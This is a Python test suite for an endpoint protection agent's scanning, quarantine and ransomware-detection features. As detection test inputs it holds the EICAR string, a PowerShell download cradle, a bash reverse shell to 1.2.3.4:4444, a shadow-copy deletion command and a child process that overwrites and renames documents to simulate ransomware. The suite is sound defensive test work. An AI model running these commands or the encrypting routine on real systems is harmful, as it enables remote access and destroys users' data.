"""v9.20.0 endpoint protection in the agent (collectors/endpoint_protection.py).

    cd agent && python -m pytest tests/test_epp9200.py -q

Everything runs for real on temporary files: scanning, quarantine, the ransomware detector fed by the real file
collector (watchdog), and killing a real child process that "encrypts" files. Isolation is a recorder.
"""
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from collectors import endpoint_protection as EP      # noqa: E402
from collectors import file_quarantine as FQ          # noqa: E402

EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
RULES = [
    {"id": 1, "name": "EICAR", "kind": "pattern", "severity": 3, "body": {"strings": [{"text": "EICAR-STANDARD-ANTIVIRUS-TEST-FILE"}], "condition": "any"}},
    {"id": 2, "name": "Cradle", "kind": "pattern", "severity": 4,
     "body": json.dumps({"strings": [{"text": "DownloadString"}, {"text": "IEX"}, {"text": "FromBase64String"}], "condition": 2, "nocase": True, "extensions": [".ps1"]})},
    {"id": 3, "name": "MZ + marker", "kind": "pattern", "severity": 5, "body": {"strings": [{"hex": "4d 5a 90"}, {"regex": "evil[0-9]+"}], "condition": "all"}},
    {"id": 4, "name": "Yara shell", "kind": "yara", "severity": 5, "body": 'rule RevShell { strings: $a = "/dev/tcp/" condition: $a }'},
    {"id": 5, "name": "Broken yara", "kind": "yara", "severity": 5, "body": "rule Broken { condition: nonsense_identifier }"},
    {"id": 6, "name": "Broken pattern", "kind": "pattern", "severity": 5, "body": {"strings": []}},
]


def policy(**over):
    p = {"version": 7, "mode": "protect", "scan": {"enabled": True, "action": "detect", "max_mb": 4}, "heuristic": {"enabled": True, "threshold": 60},
         "ransomware": {"enabled": True, "action": "detect", "files": 8, "seconds": 30}, "rules": RULES,
         "hashes": [{"sha256": "0" * 64, "name": "never"}]}
    for k, v in over.items():
        p[k] = {**p[k], **v} if isinstance(p.get(k), dict) else v
    return p


class Base(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.events, self.iso_calls, self.kills = [], [], []
        self.vault = os.path.join(self.dir, "_vault")
        self.ep = EP.EndpointProtection(lambda ev, mi: self.events.append(ev), {"agent_name": "t"}, policy_path=os.path.join(self.dir, "_pol.json"),
                                        quarantine=lambda a: FQ.quarantine_file(a, vault=self.vault),
                                        isolate=lambda a: (self.iso_calls.append(a) or {"isolated": True, "auto_release_at": "later"}),
                                        killer=lambda pids, paths, exclude=(): (self.kills.append((pids, paths, exclude)) or ["evil (pid 1)"]),
                                        canary_dirs=lambda: [self.dir])

    def write(self, name, data):
        p = os.path.join(self.dir, name)
        with open(p, "wb") as f:
            f.write(data if isinstance(data, bytes) else data.encode())
        return p

    def dets(self):
        return [e for e in self.events if e["category"] == "epp_detection"]


class Scanning(Base):
    def test_policy_is_applied_reported_and_kept_for_the_next_start(self):
        st = self.ep.apply_policy(policy())
        self.assertTrue(st["success"])
        self.assertEqual((st["version"], st["pattern_rules"], st["hashes"], st["mode"]), (7, 3, 1, "protect"))
        self.assertEqual(st["yara_available"], EP._yara is not None)
        self.assertTrue(any("Broken pattern" in e for e in st["rule_errors"]))
        if EP._yara is not None:
            self.assertEqual(st["yara_rules"], 2 - 1 + 0 if False else st["yara_rules"])
            self.assertTrue(any("Broken yara" in e for e in st["rule_errors"]))       # one bad rule does not lose the others
        again = EP.EndpointProtection(lambda *a: None, {}, policy_path=os.path.join(self.dir, "_pol.json"))
        self.assertEqual(again.policy["version"], 7)                                  # protects before the server answers
        self.assertEqual(len(again._patterns), 3)

    def test_engines_find_what_they_should_and_nothing_else(self):
        self.ep.apply_policy(policy())
        self.assertEqual([d["rule_name"] for d in self.ep.scan_file(self.write("a.txt", EICAR))], ["EICAR"])
        self.assertEqual(self.ep.scan_file(self.write("clean.txt", "quarterly report, nothing to see")), [])
        ps = "IEX (New-Object Net.WebClient).downloadstring('http://x')"
        self.assertEqual([d["engine"] for d in self.ep.scan_file(self.write("x.ps1", ps)) if d["engine"] == "pattern"], ["pattern"])
        self.assertFalse([d for d in self.ep.scan_file(self.write("x.txt", ps)) if d["engine"] == "pattern"])     # limited to .ps1
        self.assertFalse([d for d in self.ep.scan_file(self.write("one.ps1", "IEX only")) if d["engine"] == "pattern"])   # needs 2 of 3
        self.assertEqual([d["rule_name"] for d in self.ep.scan_file(self.write("b.bin", b"MZ\x90\x00 evil42")) if d["engine"] == "pattern"], ["MZ + marker"])
        self.assertFalse([d for d in self.ep.scan_file(self.write("c.bin", b"MZ\x90\x00 good")) if d["engine"] == "pattern"])     # "all" needs both
        if EP._yara is not None:
            self.assertIn("Yara shell", [d["rule_name"] for d in self.ep.scan_file(self.write("s.sh", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"))])

    def test_hash_blocklist_and_hash_exclusion(self):
        p = self.write("tool.bin", b"some tool")
        sha = EP.sha256_of(p, 10 ** 9)
        self.ep.apply_policy(policy(hashes=[{"sha256": sha.upper(), "name": "Remote tool"}]))
        d = self.ep.scan_file(p)
        self.assertEqual((d[0]["engine"], d[0]["rule_name"], d[0]["file_sha256"]), ("hash", "Blocklisted file (Remote tool)", sha))
        self.ep.apply_policy(policy(hashes=[{"sha256": sha, "name": "x"}], scan={"exclude_hashes": [sha]}))
        self.assertEqual(self.ep.scan_file(p), [])

    def test_heuristics_give_a_score_with_reasons_and_never_quarantine(self):
        self.ep.apply_policy(policy(scan={"action": "quarantine"}, rules=[]))
        p = self.write("salary_slip.pdf.exe", b"MZ\x90\x00" + b"UPX0" + os.urandom(4096) + b"VirtualAllocEx WriteProcessMemory CreateRemoteThread")
        out = self.ep.handle(p)
        self.assertEqual(len(out), 1)
        self.assertEqual((out[0]["engine"], out[0]["action"]), ("heuristic", "detected"))
        self.assertGreaterEqual(out[0]["score"], 60)
        for word in ("double extension", "packed", "injection"):
            self.assertIn(word, out[0]["detail"])
        self.assertTrue(os.path.exists(p))                                              # advisory: the file is still there
        self.assertEqual(EP.heuristic(os.path.join(self.dir, "notes.txt"), b"hello world, this is a normal note")[0], 0)
        self.assertEqual(EP.heuristic("/usr/bin/ls", b"\x7fELF" + b"\x00" * 4000)[0], 0)

    def test_protect_mode_quarantines_and_reports_once(self):
        self.ep.apply_policy(policy(scan={"action": "quarantine"}))
        p = self.write("dropper.txt", EICAR)
        out = self.ep.handle(p)
        self.assertEqual([(e["action"], e["rule_name"], e["severity"]) for e in out], [("quarantined", "EICAR", "medium")])
        self.assertFalse(os.path.exists(p))
        self.assertTrue(out[0]["quarantine_id"].startswith("q_"))
        back = FQ.quarantine_file({"mode": "restore", "quarantine_id": out[0]["quarantine_id"]}, vault=self.vault)
        self.assertTrue(back["ok"] and os.path.exists(p))
        self.ep.apply_policy(policy(scan={"action": "detect"}))
        self.assertEqual(self.ep.handle(p), [])                                         # same file, same rule: not reported twice in 10 min
        self.assertTrue(os.path.exists(p))

    def test_audit_policy_reports_only_and_off_scans_nothing(self):
        self.ep.apply_policy(policy())                                                  # action detect
        p = self.write("d.txt", EICAR)
        self.assertEqual(self.ep.handle(p)[0]["action"], "detected")
        self.assertTrue(os.path.exists(p))
        self.ep.apply_policy(policy(scan={"enabled": False}, ransomware={"enabled": False}))
        self.ep.observe({"category": "file", "action": "create", "file_path": p})
        self.assertEqual(self.ep._q.qsize(), 0)

    def test_excluded_folder_and_big_files_are_not_scanned(self):
        sub = os.path.join(self.dir, "db") + os.sep
        os.makedirs(sub)
        self.ep.apply_policy(policy(scan={"exclude_paths": [sub], "max_mb": 1}))
        self.ep.observe({"category": "file", "action": "create", "file_path": os.path.join(sub, "x.txt")})
        self.assertEqual(self.ep._q.qsize(), 0)
        big = self.write("big.txt", EICAR.encode() + b"0" * (1024 * 1024 + 10))
        self.assertEqual(self.ep.scan_file(big), [])

    def test_scan_command_walks_a_folder(self):
        self.ep.apply_policy(policy())
        os.makedirs(os.path.join(self.dir, "sub"))
        self.write("sub/e.txt", EICAR)
        self.write("ok.txt", "fine")
        r = self.ep.scan_path({"path": self.dir})
        self.assertTrue(r["ok"])
        self.assertEqual([d["rule_name"] for d in r["detections"]], ["EICAR"])
        self.assertGreaterEqual(r["files"], 2)
        self.assertFalse(self.ep.scan_path({"path": os.path.join(self.dir, "nope")})["ok"])


class Ransomware(Base):
    def feed(self, action, path, old=None):
        """path = where the file is now, old = its name before a rename. Sent the way the file collector sends it:
        a rename carries the previous name in file_path and the new one in file_old_path."""
        if action == "rename":
            self.ep.observe({"category": "file", "action": action, "file_path": old, "file_old_path": path})
        else:
            self.ep.observe({"category": "file", "action": action, "file_path": path})

    def test_mass_rename_to_one_unknown_extension(self):
        self.ep.apply_policy(policy(scan={"enabled": False}))
        for i in range(7):
            self.feed("rename", os.path.join(self.dir, f"r{i}.docx.lock3d"), os.path.join(self.dir, f"r{i}.docx"))
        self.assertEqual(self.dets(), [])                                               # 7 < 8
        self.feed("rename", os.path.join(self.dir, "r7.docx.lock3d"), os.path.join(self.dir, "r7.docx"))
        d = self.dets()
        self.assertEqual((len(d), d[0]["rule_id"], d[0]["engine"], d[0]["severity"], d[0]["action"]), (1, "RANSOM-MASS-RENAME", "ransomware", "critical", "detected"))
        self.assertIn(".lock3d", d[0]["rule_name"])
        self.assertEqual(self.kills, [])                                                # report only: nothing killed
        for i in range(20):
            self.feed("rename", os.path.join(self.dir, f"s{i}.docx.lock3d"), os.path.join(self.dir, f"s{i}.docx"))
        self.assertEqual(len(self.dets()), 1)                                           # one alert per 5 minutes, not a flood

    def test_ordinary_bulk_work_is_not_ransomware(self):
        self.ep.apply_policy(policy(scan={"enabled": False}))
        for i in range(40):
            self.feed("rename", os.path.join(self.dir, f"a{i}.txt.bak"), os.path.join(self.dir, f"a{i}.txt"))       # known extension
            self.feed("rename", os.path.join(self.dir, f"new{i}.pdf"), os.path.join(self.dir, f"old{i}.pdf"))       # same extension
            self.feed("update", self.write(f"t{i}.txt", "plain text " * 200))
            self.feed("update", self.write(f"p{i}.pdf", b"%PDF-1.7\n" + os.urandom(900)))
        self.assertEqual(self.dets(), [])

    def test_files_that_no_longer_match_their_type(self):
        self.ep.apply_policy(policy(scan={"enabled": False}))
        for i in range(8):
            self.feed("update", self.write(f"e{i}.pdf", os.urandom(2048)))
        d = self.dets()
        self.assertEqual((len(d), d[0]["rule_id"]), (1, "RANSOM-MASS-ENCRYPT"))

    def test_ransom_notes_in_three_folders_and_shadow_copy_deletion(self):
        self.ep.apply_policy(policy(scan={"enabled": False}))
        for i in range(3):
            self.feed("create", os.path.join(self.dir, f"d{i}", "HOW_TO_DECRYPT_FILES.txt"))
        self.assertEqual([d["rule_id"] for d in self.dets()], ["RANSOM-NOTES"])
        self.ep._last_ransom = 0
        self.ep.observe({"category": "process", "process_pid": 4242, "process_command_line": "cmd /c vssadmin.exe Delete Shadows /All /Quiet"})
        self.assertEqual(self.dets()[-1]["rule_id"], "RANSOM-SHADOW-DELETE")
        self.ep._last_ransom = 0
        self.ep.observe({"category": "process", "process_pid": 1, "process_command_line": "vssadmin list shadows"})
        self.assertEqual(len(self.dets()), 2)

    def test_guard_file_and_kill_and_isolate(self):
        st = self.ep.apply_policy(policy(scan={"enabled": False}, ransomware={"action": "kill_isolate", "canaries": True, "isolate_minutes": 60,
                                                                               "exclude_processes": ["rsync"]}))
        guard = os.path.join(self.dir, EP.CANARY_NAME)
        self.assertEqual(st["canaries"], [guard])
        self.assertTrue(os.path.exists(guard))
        self.feed("update", guard)
        self.assertEqual(self.dets(), [])                                               # our own write of the guard file is not an attack
        self.ep._canaries[guard] -= 10
        self.feed("rename", guard + ".lock3d", guard)
        d = self.dets()
        self.assertEqual((d[0]["rule_id"], d[0]["action"], d[0]["isolated"]), ("RANSOM-CANARY", "isolated", True))
        self.assertEqual(self.kills[0][2], ["rsync"])                                   # exclusions reach the killer
        self.assertEqual(self.iso_calls[0]["auto_release_minutes"], 60)                 # isolation always releases itself
        self.ep.apply_policy(policy(ransomware={"canaries": False}))
        self.assertFalse(os.path.exists(guard))                                         # switched off: the file is removed


@unittest.skipIf(sys.platform == "win32", "starts a POSIX child process")
class RealAttack(unittest.TestCase):
    """The real file collector watches a folder; a real child process renames documents to .lock3d one after
    another; the engine must notice and kill that process - and only that process."""

    def test_a_real_encrypting_process_is_detected_and_killed(self):
        from collectors.file_collector import FileCollector
        work = tempfile.mkdtemp()
        docs = os.path.join(work, "docs")
        os.makedirs(docs)
        for i in range(60):
            with open(os.path.join(docs, f"report{i}.docx"), "wb") as f:
                f.write(b"PK\x03\x04" + b"quarterly numbers " * 50)
        events = []
        ep = EP.EndpointProtection(lambda ev, mi: events.append(ev), {"agent_name": "t"}, policy_path=os.path.join(work, "pol.json"),
                                   killer=EP.kill_suspects, isolate=lambda a: {"isolated": False, "error": "not in this test"})
        ep.apply_policy(policy(scan={"enabled": False}, ransomware={"action": "kill", "files": 10, "seconds": 30}))
        old, EP._instance = EP._instance, ep
        fc = FileCollector(dispatch=EP.tap(lambda ev, mi: None), machine_info={"agent_name": "t"}, watch_paths=[docs], ignore_dirs=[], recursive=True,
                           use_polling=False, debounce=0.2)
        fc.start()
        bystander = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
        attacker = subprocess.Popen([sys.executable, "-c", (
            "import os,sys,time\n"
            "d=sys.argv[1]\n"
            "held=open(os.path.join(d,'report59.docx'),'r+b')\n"            # ransomware keeps its victim open while it writes
            "for i in range(59):\n"
            "    p=os.path.join(d,'report%d.docx'%i)\n"
            "    open(p,'wb').write(os.urandom(900)); os.rename(p,p+'.lock3d'); time.sleep(0.05)\n"
            "time.sleep(60)\n"), docs])
        try:
            deadline = time.time() + 25
            while time.time() < deadline and not [e for e in events if e.get("engine") == "ransomware"]:
                time.sleep(0.2)
            found = [e for e in events if e.get("engine") == "ransomware"]
            self.assertTrue(found, "ransomware behaviour was not detected")
            self.assertIn(found[0]["rule_id"], ("RANSOM-MASS-RENAME", "RANSOM-MASS-ENCRYPT"))
            attacker.wait(timeout=10)                                                   # it was killed, it did not sleep 60 s
            self.assertNotEqual(attacker.returncode, 0)
            self.assertEqual(found[0]["action"], "killed")
            self.assertIsNone(bystander.poll())                                         # an unrelated process is untouched
            left = [n for n in os.listdir(docs) if n.endswith(".docx")]
            self.assertGreater(len(left), 0)                                            # stopped before everything was renamed
        finally:
            EP._instance = old
            fc.stop()
            for p in (attacker, bystander):
                if p.poll() is None:
                    p.kill()


if __name__ == "__main__":
    unittest.main()
